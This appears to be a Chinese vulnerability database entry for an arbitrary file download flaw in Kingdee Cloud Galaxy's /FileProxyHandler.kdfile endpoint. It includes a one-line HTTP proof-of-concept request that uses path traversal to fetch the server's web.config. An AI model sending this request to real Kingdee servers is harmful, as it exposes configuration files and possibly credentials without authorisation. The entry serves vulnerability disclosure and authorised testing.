---
title: 金蝶云星空 /FileProxyHandler.kdfile 路径存在任意文件下载
cve: ''
severity: 高危
type: 文件读取
vendor: 金蝶
product: 金蝶云星空
published: '2023-10-23'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/ebcb2dff-6892-4180-864c-5794ca561a3a
biupoc_url: https://poc.biu.life/ti/uU8edKNjnVOc47TuYS69doDGiOe75Qq-CWYGHT6EcIpyr4uEG0NsB0RCWa1aUYI7-6Bj_CTAVBi5XHOb4ZdBDTyqRM3ALtR2eHhfYkXoQ9OUCuCUpb-RhAewCCLmmPW4Q3M
references:
- https://stack.chaitin.com/vuldb/detail/ebcb2dff-6892-4180-864c-5794ca561a3a
---

# 金蝶云星空 /FileProxyHandler.kdfile 路径存在任意文件下载

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uU8edKNjnVOc47TuYS69doDGiOe75Qq-CWYGHT6EcIpyr4uEG0NsB0RCWa1aUYI7-6Bj_CTAVBi5XHOb4ZdBDTyqRM3ALtR2eHhfYkXoQ9OUCuCUpb-RhAewCCLmmPW4Q3M) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：金蝶云星空
- **收录日期**：2023-10-23
- **PoC 状态**：Public

## 描述

金蝶云星空 /FileProxyHandler.kdfile 任意文件读取，攻击者可以获取服务器文件信息

## PoC

```http
GET /FileProxyHandler.kdfile?Area=0&F=..%2F..%2Fweb.config&Ope=SDL&Step=100000 HTTP/1.1
```

独立文件：[`pocs/2023/2023_金蝶云星空-fileproxyhandler-kdfile-路径存在任意文件下载.http`](../../pocs/2023/2023_金蝶云星空-fileproxyhandler-kdfile-路径存在任意文件下载.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/ebcb2dff-6892-4180-864c-5794ca561a3a
